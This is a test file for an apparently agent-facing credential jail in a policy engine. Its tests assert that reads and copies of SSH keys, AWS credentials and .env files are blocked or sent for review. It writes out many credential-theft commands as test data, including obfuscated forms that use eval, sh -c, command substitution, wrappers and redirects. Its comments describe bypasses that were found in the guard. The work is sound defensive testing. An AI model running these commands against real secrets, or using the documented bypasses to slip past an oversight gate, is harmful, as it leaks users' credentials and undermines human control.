/**
 * Jail gauntlet (task #19, surface 1) — prove the credential jail AT THE GATE.
 *
 * Why this suite exists: jail's only gate-level coverage
 * (jail.integration.test.ts) asserts through `node9 explain`, which
 * [[project_jail_add_path]] records as under-reporting and not ground truth.
 * This probes `node9 check` — the layer that actually decides — with the payload
 * a real agent hook sends.
 *
 * ⚠️ IT FOUND A REAL BUG ON THE FIRST PROBE (see `read/grep` cases below):
 *   `node9 jail add <path>` prints "AI reads of this path now BLOCK", and Bash
 *   reads ARE blocked — but the `Read` and `Grep` tools are ALLOWED, because:
 *     • `jail add` enables the shield named `user-jail` (shields/jail.ts:18,
 *       USER_JAIL_SHIELD), while
 *     • the orchestrator guard that exists precisely to stop Read/Grep/Glob
 *       fast-pathing past a jail checks `readActiveShields().includes(
 *       'project-jail')` — the OTHER shield name.
 *   So `Read`/`Grep` hit the ignoredTools fast-path allow and never reach the
 *   jail's rules. Read is the primary way an agent reads a file, so the jail is
 *   inert on its main path while reporting success.
 *
 * Note on the earlier "bash bypass was a misdiagnosis" note: that investigation
 * checked BASH (which genuinely works) and concluded the jail was fine. The gap
 * is the opposite direction — the file tools, not the shell.
 */
import { describe, it, expect, beforeAll, afterEach } from 'vitest';
import fs from 'fs';
import path from 'path';
import {
  FS_READ_TOOLS,
  COMMAND_WRAPPERS,
  COPY_VERBS as ENGINE_COPY_VERBS,
  PATTERN_VERB_NAMES,
  sampleCopyCommand,
  analyzeFsOperation,
} from '@node9/policy-engine';
import {
  CLI,
  makeHome,
  runCli,
  probe,
  seedBuiltinJailHome,
  explain,
  cleanup,
  writeConfig,
  writeCloudCache,
} from './helpers/gauntlet';

const homes: string[] = [];
function jailedHome(): { home: string; jailed: string } {
  const home = makeHome('node9-jail-gauntlet-');
  homes.push(home);
  const jailed = path.join(home, '.secrets');
  fs.mkdirSync(jailed, { recursive: true });
  const r = runCli(home, ['jail', 'add', jailed]);
  expect(r.error).toBeUndefined();
  expect(r.status).toBe(0);
  return { home, jailed };
}

/**
 * The ORG-managed jail (task #22): managedConfig.jailPaths, no `jail add`.
 * It enables no shield and writes no local path store — it only injects
 * org:-prefixed rules — which is why it kept task #20's file-tool bypass after
 * the local jail was fixed. Local mode is `observe` here on purpose: that is
 * the exact production shape (task #21) and it must not soften the mandate.
 */
function orgJailedHome(): { home: string; jailed: string } {
  const home = makeHome('node9-jail-gauntlet-org-');
  homes.push(home);
  const jailed = path.join(home, '.secrets');
  fs.mkdirSync(jailed, { recursive: true });
  writeConfig(home, {
    settings: {
      mode: 'observe',
      approvalTimeoutMs: 0,
      approvers: { native: false, browser: false, cloud: false, terminal: false },
    },
    policy: {},
  });
  writeCloudCache(home, {
    fetchedAt: '2026-07-01T00:00:00Z',
    rules: [],
    managedConfig: { jailPaths: [{ path: jailed, verdict: 'block' }] },
  });
  return { home, jailed };
}

beforeAll(() => {
  expect(fs.existsSync(CLI), `built CLI missing at ${CLI} — run npm run build`).toBe(true);
});
afterEach(() => {
  for (const h of homes.splice(0)) cleanup(h);
});

describe('jail gauntlet — the credential jail holds at the real gate', () => {
  // ── CONTROL: without this passing, every "not allowed" below is vacuous ────
  it('CONTROL: a shell read of a jailed path is blocked (proves the jail armed)', () => {
    const { home, jailed } = jailedHome();
    const r = probe(home, 'Bash', { command: `cat ${jailed}/key.txt` });
    expect(r.verdict).toBe('block');
  });

  it('CONTROL: an UNjailed path is allowed (proves we are not blanket-denying)', () => {
    const { home } = jailedHome();
    const r = probe(home, 'Bash', { command: 'cat /tmp/harmless.txt' });
    expect(r.verdict).toBe('allow');
  });

  // ── THE BUG (task #20, now fixed): the file tools bypassed the jail ───────
  // `jail add` promises reads BLOCK, so these assert `block` — not merely
  // "not allow" — matching the Bash CONTROL above.
  it('the Read tool is blocked on a jailed path', () => {
    const { home, jailed } = jailedHome();
    const r = probe(home, 'Read', { file_path: path.join(jailed, 'key.txt') });
    expect(r.verdict).toBe('block');
  });

  it('the Grep tool is blocked on a jailed path (pattern field)', () => {
    const { home, jailed } = jailedHome();
    const r = probe(home, 'Grep', { pattern: path.join(jailed, 'key.txt') });
    expect(r.verdict).toBe('block');
  });

  it('the Grep tool is blocked when the jailed dir rides in `path` (real Grep shape)', () => {
    const { home, jailed } = jailedHome();
    // Real Grep exfil shape: benign pattern, jailed directory as search root.
    const r = probe(home, 'Grep', { pattern: '.*', path: jailed });
    expect(r.verdict).toBe('block');
  });

  it('the Glob tool is blocked on a jailed path', () => {
    const { home, jailed } = jailedHome();
    const r = probe(home, 'Glob', { pattern: path.join(jailed, '*') });
    expect(r.verdict).toBe('block');
  });

  it('an unjailed Read still takes the fast path (no blanket regression)', () => {
    const { home } = jailedHome();
    const r = probe(home, 'Read', { file_path: '/tmp/harmless.txt' });
    expect(r.verdict).toBe('allow');
  });

  // ── The ORG-managed jail (task #22) ───────────────────────────────────────
  // Found by the real `node9 check` e2e AFTER task #20 shipped and every unit
  // test was green: Bash blocked, Read allowed. The managed route enables no
  // shield, so the guard never armed — and the existing jail-managed.spec only
  // ever asserted Bash, the same blind spot that hid #20 in the first place.
  it('CONTROL: an org-managed jail blocks a shell read (mandate armed)', () => {
    const { home, jailed } = orgJailedHome();
    const r = probe(home, 'Bash', { command: `cat ${jailed}/key.txt` });
    expect(r.verdict).toBe('block');
  });

  it('an org-managed jail blocks the Read tool', () => {
    const { home, jailed } = orgJailedHome();
    const r = probe(home, 'Read', { file_path: path.join(jailed, 'key.txt') });
    expect(r.verdict).toBe('block');
  });

  it('an org-managed jail blocks Grep on the jailed dir', () => {
    const { home, jailed } = orgJailedHome();
    const r = probe(home, 'Grep', { pattern: '.*', path: jailed });
    expect(r.verdict).toBe('block');
  });

  it('an org-managed jail blocks Glob over the jailed dir', () => {
    const { home, jailed } = orgJailedHome();
    const r = probe(home, 'Glob', { pattern: path.join(jailed, '*') });
    expect(r.verdict).toBe('block');
  });

  it('CONTROL: an org-managed jail still allows an unjailed Read', () => {
    const { home } = orgJailedHome();
    const r = probe(home, 'Read', { file_path: '/tmp/harmless.txt' });
    expect(r.verdict).toBe('allow');
  });

  // ── Reporting vs reality ──────────────────────────────────────────────────
  // Not an enforcement assertion — a consistency one. `jail add` promises reads
  // block; whatever the gate does, the CLI and the gate must agree, or a user
  // is told they are protected when they are not.
  it('the gate agrees with what `jail add` promised about reads', () => {
    const { home, jailed } = jailedHome();
    const gate = probe(home, 'Read', { file_path: path.join(jailed, 'key.txt') });
    const e = explain(home, 'Read', path.join(jailed, 'key.txt'));
    const explainSaysAllow = /ALLOW/i.test(e.stdout ?? '');
    // The promise printed by `jail add` is "AI reads of this path now BLOCK".
    // So an allow at the gate is a broken promise regardless of what explain says.
    expect({ gate: gate.verdict, explainSaysAllow }, 'jail add promised reads BLOCK').toMatchObject(
      { gate: expect.not.stringMatching(/^allow$/) }
    );
  });
});

/**
 * The VERB axis (added 2026-08-31).
 *
 * Everything above varies WHICH TOOL carries the path — Read, Grep, Glob,
 * shell. Every shell case is `cat`. That single hard-coded verb is why
 * `base64 ~/.ssh/id_rsa` shipped undetected: it prints a file exactly like
 * `cat` does, it simply was never in the suite because nobody thought to add
 * it. A hand-written case list only ever covers what its author imagined.
 *
 * So this block DERIVES its cases from `FS_READ_TOOLS` — the same set the
 * engine consults at `shell/index.ts:1765`. Add a name to that set and it gains
 * jail coverage for free; remove one and the deletion shows up in the diff.
 * Identical rule to the one the regex beside the set already follows:
 * "DERIVED from FS_READ_TOOLS, never hand-written beside it."
 */
describe('jail gauntlet — the verb axis, derived from FS_READ_TOOLS', () => {
  for (const verb of [...FS_READ_TOOLS].sort()) {
    it(`shell: \`${verb}\` on a jailed path is blocked`, () => {
      const { home, jailed } = jailedHome();
      const r = probe(home, 'Bash', { command: `${verb} ${jailed}/key.txt` });
      expect(r.verdict, `${verb} reads file contents — the jail must stop it`).toBe('block');
    });
  }
});

/**
 * ⭐ STAGE 5a: THE PATTERN-VERB AXIS, against the BUILT-IN baseline.
 *
 * The reader axis above runs against a USER jail (`jail add`), whose rule is a
 * verb-agnostic regex over the raw command. That rule fires whatever the slot,
 * so it CANNOT witness stage 5a: a pattern verb passes it either way. This block
 * uses `~/.ssh/id_rsa` with nothing configured, so only the built-in AST tier
 * can answer, and asserts BOTH directions per verb:
 *
 *   VERB foo <jailed file>   must BLOCK   the file slot, a real read
 *   VERB <jailed string> f   must RUN     the pattern slot, a search
 *
 * DERIVED from the engine's own `PATTERN_VERB_NAMES`, so a verb added to the
 * table is exercised end to end without anyone remembering this file. The second
 * direction is the one that pays for the comparison page: `grep -n '.env'
 * .gitignore` is the single most common `.env` command in a repo.
 *
 * ⚠️ WINDOWS skipped for the reason pinned at the engine-level block below:
 * mvdan eats `\` as a POSIX escape, so the built-in jail never fires there.
 */
describe.skipIf(process.platform === 'win32')(
  'jail gauntlet — stage 5a: the pattern-verb axis, derived from PATTERN_VERB_NAMES',
  () => {
    for (const verb of [...PATTERN_VERB_NAMES].sort()) {
      it(`\`${verb}\` reading a jailed FILE is blocked`, () => {
        const { home } = jailedHome();
        const ssh = path.join(home, '.ssh');
        fs.mkdirSync(ssh, { recursive: true });
        const r = probe(home, 'Bash', {
          command: `${verb} needle ${path.join(ssh, 'id_rsa')}`,
        });
        expect(r.verdict, `${verb} on a jailed file is a read`).toBe('block');
      });

      it(`\`${verb}\` SEARCHING FOR the jail name still runs`, () => {
        const { home } = jailedHome();
        fs.writeFileSync(path.join(home, 'notes.txt'), 'x\n');
        const r = probe(home, 'Bash', {
          command: `${verb} .env ${path.join(home, 'notes.txt')}`,
        });
        expect(r.verdict, `${verb} searching for the STRING reads no credential`).toBe('allow');
      });
    }

    it('CONTROL: the same string one slot over still blocks', () => {
      const { home } = jailedHome();
      const ssh = path.join(home, '.ssh');
      fs.mkdirSync(ssh, { recursive: true });
      const r = probe(home, 'Bash', { command: `grep -rn ${path.join(ssh, 'config')} docs/` });
      expect(r.verdict, 'the pattern slot is excused by SLOT, not by shape').toBe('allow');
      const r2 = probe(home, 'Bash', { command: `grep -rn foo ${path.join(ssh, 'config')}` });
      expect(r2.verdict, 'and the file slot is not').toBe('block');
    });
  }
);

/**
 * ⭐ STAGE 6: THE RUNTIME-RESOLVED VALUE, against the BUILT-IN baseline.
 *
 * Every row here was ALLOW at this gate on 2.20.0 with a real credential path
 * behind the variable or substitution, and every one is the shape an engineer
 * types by accident (`$HOME`) or an attacker types on purpose (`$(echo …)`). The
 * reader axis above runs under a USER jail whose rule is a regex over the raw
 * text, so it cannot witness any of this: the text `$HOME/.ssh` never matched.
 * These rows use `~/.ssh/id_rsa` with nothing configured, so only the AST tier
 * can answer, and the control is the plain spelling.
 *
 * ⚠️ WINDOWS skipped for the reason pinned at the engine-level block below.
 */
describe.skipIf(process.platform === 'win32')(
  'jail gauntlet — stage 6: a value resolved at runtime is judged',
  () => {
    const keyIn = (home: string) => {
      const ssh = path.join(home, '.ssh');
      fs.mkdirSync(ssh, { recursive: true });
      const key = path.join(ssh, 'id_rsa');
      fs.writeFileSync(key, 'x\n');
      return key;
    };

    it('CONTROL: the plain spelling blocks', () => {
      const { home } = jailedHome();
      const r = probe(home, 'Bash', { command: `cat ${keyIn(home)}` });
      expect(r.verdict, 'without this the rows below prove nothing').toBe('block');
    });

    it.each([
      ['$HOME', (k: string) => `cat ${k.replace(/^.*(?=\/\.ssh\/)/, '$HOME')}`, 'block'],
      ['"$HOME"', (k: string) => `cat "${k.replace(/^.*(?=\/\.ssh\/)/, '$HOME')}"`, 'block'],
      ['${HOME}', (k: string) => `cat ${k.replace(/^.*(?=\/\.ssh\/)/, '${HOME}')}`, 'block'],
      [
        'a copy through $HOME',
        (k: string) => `cp ${k.replace(/^.*(?=\/\.ssh\/)/, '$HOME')} /tmp/n9-k`,
        'review',
      ],
      ['an assignment', (k: string) => `K=${k}; cat $K`, 'block'],
      ['an exported assignment', (k: string) => `export K=${k}; cat $K`, 'block'],
      ['two hops', (k: string) => `S=$HOME/.ssh; D=$S/${path.basename(k)}; cat $D`, 'block'],
      ['$(echo …)', (k: string) => `cat $(echo ${k})`, 'block'],
      ['backticks', (k: string) => `cat \`echo ${k}\``, 'block'],
      [
        'a substitution inside a word',
        (k: string) => `cat $(echo ${path.dirname(k)})/${path.basename(k)}`,
        'block',
      ],
      ['two levels of eval', (k: string) => `eval "eval \\"cat ${k}\\""`, 'block'],
      ['two levels of sh -c', (k: string) => `sh -c "sh -c \\"cat ${k}\\""`, 'block'],
      ["find's action", (k: string) => `find /tmp -maxdepth 0 -exec cat ${k} \;`, 'block'],
    ])('%s', (_label, mk, want) => {
      const { home } = jailedHome();
      const r = probe(home, 'Bash', { command: mk(keyIn(home)) });
      expect(r.verdict).toBe(want);
    });

    it.each([
      ['the home itself is not a credential', () => `cat $HOME/notes.txt`],
      ['key USE through $HOME', () => `ssh -i $HOME/.ssh/id_rsa host`],
      ['key INSTALL through $HOME', () => `cp /tmp/ci_key $HOME/.ssh/id_rsa`],
      ['a reassigned HOME is not the real home', () => `HOME=/tmp/fake; cat $HOME/id_rsa`],
      ['a genuinely dynamic substitution', () => `cat $(find $HOME/project -name 'id_*')`],
      ['a pattern that mentions the jail', () => `grep -rn "\\.ssh/" $DIR`],
      ['the CI idiom the rejected regex would have hit', () => `cat $TEMPLATE | envsubst > .env`],
    ])('%s still runs', (_label, mk) => {
      const { home } = jailedHome();
      keyIn(home);
      const r = probe(home, 'Bash', { command: mk() });
      expect(r.verdict).toBe('allow');
    });

    // Founder decision 2026-11-21: not resolved, but a listing of ~/.ssh names
    // nothing except held files, so reading its names is `cat ~/.ssh/*`.
    it('a listing of ~/.ssh whose names are read is blocked', () => {
      const { home } = jailedHome();
      keyIn(home);
      const r = probe(home, 'Bash', { command: `cat $(find $HOME/.ssh -name 'id_*')` });
      expect(r.verdict).toBe('block');
    });
  }
);

/**
 * JAIL-19 at the real gate. The normaliser rewrote a quoted word into its
 * literal unquoted, so `sed 's/(a)/b/'` became `sed s/(a)/b/`, the rewritten
 * command no longer parsed, and the jail read nothing: the recorded demo
 * command masking a Stripe key with sed capture groups was ALLOWED and ran.
 */
describe.skipIf(process.platform === 'win32')(
  'jail gauntlet — JAIL-19: a quoted shell metacharacter does not hide the read',
  () => {
    const keyIn = (home: string) => {
      const ssh = path.join(home, '.ssh');
      fs.mkdirSync(ssh, { recursive: true });
      const key = path.join(ssh, 'id_rsa');
      fs.writeFileSync(key, 'x\n');
      return key;
    };

    it('CONTROL: the same pipeline without a paren blocks', () => {
      const { home } = jailedHome();
      const r = probe(home, 'Bash', { command: `grep x ${keyIn(home)} | sed 's/a/b/'` });
      expect(r.verdict, 'without this the rows below prove nothing').toBe('block');
    });

    it.each([
      ['a balanced pair in sed', (k: string) => `grep x ${k} | sed 's/(a)/b/'`],
      [
        'the recorded masking command',
        (k: string) => `grep -i stripe ${k} | sed -E 's/=(.{8}).*(.{4})$/=\\1…\\2/'`,
      ],
      ['a later statement', (k: string) => `cat ${k}; echo '(a)'`],
      ['a quoted #', (k: string) => `echo '#'; cat ${k}`],
      ['a quoted double quote', (k: string) => `echo 'a"b'; cat ${k}`],
      ['a quoted $(', (k: string) => `echo '$(x'; cat ${k}`],
    ])('%s blocks', (_label, mk) => {
      const { home } = jailedHome();
      const r = probe(home, 'Bash', { command: mk(keyIn(home)) });
      expect(r.verdict).toBe('block');
    });
  }
);

/** Build a command that MOVES rather than prints, per verb. */
function copyCmd(verb: string, src: string): string {
  if (verb === 'tar') return `tar cf /tmp/n9-gauntlet.tar ${src}`;
  if (verb === 'ln') return `ln -s ${src} /tmp/n9-gauntlet-link`;
  return `${verb} ${src} /tmp/n9-gauntlet-copy`;
}
const COPY_VERBS = ['cp', 'install', 'ln', 'rsync', 'tar'];

/**
 * ⭐ The two jails do NOT share a mechanism, and it decides copy coverage.
 *
 * Written 2026-08-31 after this suite refuted the assumption behind
 * `BUGS.md` § A. § A says copy verbs escape the jail. That is true of the
 * BUILT-IN baseline only — a `jail add` / fleet path covers them fine:
 *
 *   user + org jail  →  `pathRules` emits a bash rule matching the PATH
 *                       anywhere in the command (shields/build.ts:107).
 *                       Verb-agnostic, so `cp`/`tar`/`rsync` are caught.
 *   built-in baseline → `analyzeFsOperation`, which resolves the VERB first
 *                       and only then its target paths. A verb outside
 *                       `FS_READ_TOOLS` is never reached, so copying escapes.
 *
 * Same promise, two implementations, opposite coverage — the four-list problem
 * in miniature. These blocks pin both halves so the difference can't drift.
 */
describe('jail gauntlet — copy verbs ARE covered by a user/org jail', () => {
  for (const verb of COPY_VERBS) {
    it(`\`${verb}\` out of a user-jailed dir is blocked`, () => {
      const { home, jailed } = jailedHome();
      const r = probe(home, 'Bash', { command: copyCmd(verb, `${jailed}/key.txt`) });
      expect(r.verdict, `the path rule matches ${verb} regardless of verb`).toBe('block');
    });
  }
});

/**
 * BUGS.md § A — CLOSED 2026-09-12 by stage 4 (argument position + copy verbs).
 *
 * This block was INVERTED for twelve days: it asserted that `cp`/`tar`/`rsync`
 * still escaped the built-in jail, so the gap was a fact CI read every run
 * instead of a line in a doc. Its own instruction was "when you fix one this
 * test fails -- that is success; move the verb into the covered block". All
 * five moved at once, so the block became this: the same loop over the file's
 * own five-verb list, now asserting the covered verdict. The FULL engine table
 * is exercised by the derived stage-4 block below.
 *
 * The verdict is REVIEW, not block, by decision: `tar czf ssh-backup.tgz
 * ~/.ssh` and `tar czf /tmp/s.tgz ~/.ssh` are the same verb, slot and path,
 * and a hard block would break every backup script. Headless Claude Code
 * denies an ask (measured), so CI is still stopped.
 *
 * ⚠️ WINDOWS — skipped for the reason documented at the engine-level block
 * below: mvdan eats `\` as a POSIX escape, so the built-in jail never fires
 * for ANY verb there. Skipping hides nothing; the gap is pinned there.
 */
describe.skipIf(process.platform === 'win32')(
  'jail gauntlet — copy verbs are REVIEWED by the BUILT-IN baseline (BUGS.md § A, closed)',
  () => {
    for (const verb of COPY_VERBS) {
      it(`\`${verb}\` on ~/.ssh is a review`, () => {
        const { home } = jailedHome();
        const ssh = path.join(home, '.ssh');
        fs.mkdirSync(ssh, { recursive: true });
        const r = probe(home, 'Bash', { command: copyCmd(verb, path.join(ssh, 'id_rsa')) });
        expect(r.verdict, `${verb} moves the baseline secret out -- must be reviewed`).toBe(
          'review'
        );
      });
    }

    it('CONTROL: a PRINTING verb on the same baseline path IS blocked', () => {
      const { home } = jailedHome();
      const ssh = path.join(home, '.ssh');
      fs.mkdirSync(ssh, { recursive: true });
      const r = probe(home, 'Bash', { command: `cat ${path.join(ssh, 'id_rsa')}` });
      expect(r.verdict, 'without this the block above proves nothing').toBe('block');
    });
  }
);

/**
 * ⚠️ KNOWN UNCOVERED — the AST tier is blind to Windows backslash paths.
 *
 * Pure-function assertions, so they run on EVERY platform: the gap stays
 * visible on Linux CI instead of only surfacing when a Windows runner happens
 * to execute the integration block above.
 *
 * `mvdan-sh` treats `\` as a POSIX escape and removes it, so a real Windows
 * path arrives at the matcher with no separators. Consequence on a real
 * Windows box: the built-in jail (`~/.ssh`, `~/.aws`, `.env`) never fires —
 * not merely for copy verbs, for everything.
 *
 * ⛔ Bigger and NOT yet measured: the destructive AST rules (rm / mkfs / dd)
 * very likely go blind the same way, since this is a parse-level loss rather
 * than a matcher-level one.
 *
 * ⭐ These use `it.fails`, NOT an assertion that the gap exists. The difference
 * matters. Asserting the broken value (`toBeNull()`) would write the bug into
 * the suite as if it were the spec: a reader sees the wrong expectation, and
 * whoever fixes the parser gets a red test whose easiest "fix" is to edit the
 * assertion — silently re-hiding the gap. With `it.fails` the body states the
 * DESIRED behaviour and only the marker says "known broken", so a fix makes
 * vitest raise `Expect test to fail`, which cannot be satisfied by weakening
 * an assertion — only by deleting the marker. Verified, not assumed.
 */
describe('AST tier — Windows path blindness (known gap)', () => {
  const WIN_CASES: Array<[string, string]> = [
    ['~/.ssh', 'cat C:\\Users\\x\\.ssh\\id_rsa'],
    ['~/.aws', 'cat C:\\Users\\x\\.aws\\credentials'],
    ['.env', 'cat C:\\proj\\.env'],
  ];
  for (const [label, cmd] of WIN_CASES) {
    // Closed by fw#372 A7: the jail reads an unquoted drive path as written
    // (windowsDrivePathSpelling). Marker deleted, expectation untouched, as
    // the note above prescribes.
    it(`a Windows backslash path is detected: ${label}`, () => {
      expect(analyzeFsOperation(cmd)?.verdict).toBe('block');
    });
  }

  // Was the fourth `it.fails` case ("quoted: quotes do not help"). Closed by
  // JAIL-19: the jail reader now parses the RAW command, where the quoted word
  // keeps its backslashes, instead of a normalised reading that had unquoted
  // it. Marker deleted, expectation untouched, as the note above prescribes.
  it('a QUOTED Windows backslash path is detected (closed by JAIL-19)', () => {
    expect(analyzeFsOperation('cat "C:\\Users\\x\\.ssh\\id_rsa"')?.verdict).toBe('block');
  });

  it('CONTROL: the same Windows path with FORWARD slashes IS detected', () => {
    const r = analyzeFsOperation('cat C:/Users/x/.ssh/id_rsa');
    expect(r?.verdict, 'proves the matcher is fine — only the separator breaks it').toBe('block');
  });

  it('CONTROL: the POSIX equivalent IS detected', () => {
    expect(analyzeFsOperation('cat /home/x/.ssh/id_rsa')?.verdict).toBe('block');
  });
});

/**
 * Stage 2 — REACHABILITY, at the real gate, against the BUILT-IN jail.
 *
 * The blocks above probe a `jail add` path, which the user jail guards with a
 * verb-agnostic regex over the raw command text. That regex already catches
 * `env cat <jailed>`, so it cannot witness this bug. The built-in jail
 * (`~/.ssh`, `~/.aws`, `.env`) is the AST tier, and the AST tier consulted its
 * matcher only for a reader at argv[0] with the path in argv. Measured
 * 2026-09-11, controls held: `env cat ~/.ssh/id_rsa` ALLOW, `cat < ~/.ssh/id_rsa`
 * ALLOW, `eval "cat ~/.ssh/id_rsa"` ALLOW.
 *
 * Wrapper rows are DERIVED from `COMMAND_WRAPPERS`, the set the engine's chmod
 * detector already unwraps with -- add a wrapper there and it gains a row here,
 * the same rule the verb-axis block follows for `FS_READ_TOOLS`.
 * Design: doc/jail-stage2-reachability-design.md.
 */
function builtinJailHome(): { home: string; key: string; plain: string } {
  const seeded = seedBuiltinJailHome('node9-jail-reach-');
  homes.push(seeded.home);
  return seeded;
}

// skipIf(win32) for the same documented reason as the built-in-jail block
// above: mvdan eats `\` as a POSIX escape, so the AST tier returns null for
// every Windows-shaped path. Without this the Windows matrix spawns 40+ child
// processes to watch them fail.
describe.skipIf(process.platform === 'win32')(
  'jail gauntlet — stage 2: the wrapper axis, derived from COMMAND_WRAPPERS',
  () => {
    it('controls: the built-in jail blocks a plain read and allows a plain file', () => {
      const { home, key, plain } = builtinJailHome();
      expect(probe(home, 'Bash', { command: `cat ${key}` }).verdict).toBe('block');
      expect(probe(home, 'Bash', { command: `cat ${plain}` }).verdict).toBe('allow');
    });
    for (const wrapper of [...COMMAND_WRAPPERS].sort()) {
      it(`shell: \`${wrapper} cat <key>\` is blocked`, () => {
        const { home, key } = builtinJailHome();
        const r = probe(home, 'Bash', { command: `${wrapper} cat ${key}` });
        expect(r.error, 'spawn must not fail silently').toBeUndefined();
        expect(r.status, `${wrapper} runs cat — the read must reach the jail`).toBe(2);
        expect(r.verdict).toBe('block');
      });
      // The plain-file half is pinned per-wrapper at the engine
      // (jail-reachability.spec.ts STAYS_QUIET); here it rides on the key row's
      // own home so the axis costs one spawn per wrapper, not two.
    }
  }
);

// A deliberate SUBSET of packages/policy-engine/src/policy/jail-reachability.spec.ts:
// that file is the full matrix at the engine; this block proves the shapes
// survive the real gate (taint tier, DLP, approvers). Not derived on purpose.
describe.skipIf(process.platform === 'win32')(
  'jail gauntlet — stage 2: the redirect and string axes',
  () => {
    const REDIRECT_SHAPES: Array<[string, (k: string) => string]> = [
      ['cat <', (k) => `cat < ${k}`],
      ['read builtin', (k) => `read -r L < ${k}; echo $L`],
      ['mapfile builtin', (k) => `mapfile -t A < ${k}`],
      ['exec redirect', (k) => `exec < ${k}; cat`],
      ['$(< file)', (k) => `Y=$(<${k}); echo $Y`],
      ['while loop', (k) => `while read l; do echo $l; done < ${k}`],
      ['tee', (k) => `tee /tmp/n9-reach < ${k}`],
    ];
    for (const [label, mk] of REDIRECT_SHAPES) {
      it(`shell: ${label} on the key is blocked`, () => {
        const { home, key } = builtinJailHome();
        expect(probe(home, 'Bash', { command: mk(key) }).verdict).toBe('block');
      });
    }
    // ⛔ `nc h 80 < key` is NOT here: `nc` is a network command, so the taint
    // tier runs first, cannot reach the daemon, and its review pre-empts the
    // jail's block. BUGS.md JAIL-7, pinned failing in taint-preempt.
    it('shell: a redirect from a plain file stays allowed', () => {
      const { home, plain } = builtinJailHome();
      expect(probe(home, 'Bash', { command: `sort < ${plain}` }).verdict).toBe('allow');
    });

    const STRING_SHAPES: Array<[string, (k: string) => string]> = [
      ['sh -c', (k) => `sh -c "cat ${k}"`],
      ['bash -c', (k) => `bash -c "cat ${k}"`],
      ['eval quoted', (k) => `eval "cat ${k}"`],
      ['eval bare', (k) => `eval cat ${k}`],
    ];
    for (const [label, mk] of STRING_SHAPES) {
      it(`shell: ${label} with a literal payload is blocked`, () => {
        const { home, key } = builtinJailHome();
        expect(probe(home, 'Bash', { command: mk(key) }).verdict).toBe('block');
      });
    }
    it('shell: find -exec <reader> on the directory is blocked', () => {
      const { home } = builtinJailHome();
      const r = probe(home, 'Bash', { command: `find ${path.join(home, '.ssh')} -exec cat {} +` });
      expect(r.verdict).toBe('block');
    });
  }
);

/**
 * Stage 4 — COPY VERBS against the BUILT-IN jail, at the real gate. The block
 * above ("copy verbs ARE covered by a user/org jail") proves `jail add` catches
 * them by regex; this one proves the built-in jail now does too, by SLOT, and
 * that the three false positives every reverted fix shipped stay open. A copy
 * is a REVIEW (design section 6: backup and theft are one shape), which the
 * gate reports as `ask` -> 'review'.
 */
describe.skipIf(process.platform === 'win32')(
  'jail gauntlet — stage 4: copies out of the built-in jail',
  () => {
    it('controls: read blocks, plain file allows', () => {
      const { home, key, plain } = builtinJailHome();
      expect(probe(home, 'Bash', { command: `cat ${key}` }).verdict).toBe('block');
      expect(probe(home, 'Bash', { command: `cp ${plain} /tmp/n9-plain` }).verdict).toBe('allow');
    });
    // DERIVED from the engine's COPY_VERBS: every verb and shape the engine
    // knows is exercised at the real gate, so a verb added there gains a row
    // here (the rule the reader and wrapper axes already follow).
    for (const verb of Object.keys(ENGINE_COPY_VERBS).sort()) {
      // A gist is read by whoever has the link: the read's own block.
      const want = verb.startsWith('gh gist') ? 'block' : 'review';
      it(`shell: \`${verb}\` copying the key is a ${want}`, () => {
        const { home, key } = builtinJailHome();
        const r = probe(home, 'Bash', { command: sampleCopyCommand(verb, key) });
        expect(r.error, 'spawn must not fail silently').toBeUndefined();
        if (want === 'review') expect(r.status, 'a review rides on exit 0').toBe(0);
        expect(r.verdict, r.stdout).toBe(want);
      });
    }
    it('shell: `sudo cp` of the key is a review (wrapped)', () => {
      const { home, key } = builtinJailHome();
      const r = probe(home, 'Bash', { command: `sudo cp ${key} /tmp/n9-k` });
      expect(r.error, 'spawn must not fail silently').toBeUndefined();
      expect(r.verdict, r.stdout).toBe('review');
    });
    for (const [label, mk] of [
      ['key install (dest slot)', (k: string) => `cp /tmp/ci_key ${k}`],
      ['key use (ssh -i)', (k: string) => `ssh -i ${k} host.invalid`],
      ['key use (scp -i)', (k: string) => `scp -i ${k} dist.tgz host.invalid:/srv/`],
      ['scaffolding', () => `cp .env.example .env`],
    ] as Array<[string, (k: string) => string]>) {
      it(`shell: ${label} stays allowed`, () => {
        const { home, key } = builtinJailHome();
        expect(probe(home, 'Bash', { command: mk(key) }).verdict).toBe('allow');
      });
    }
  }
);
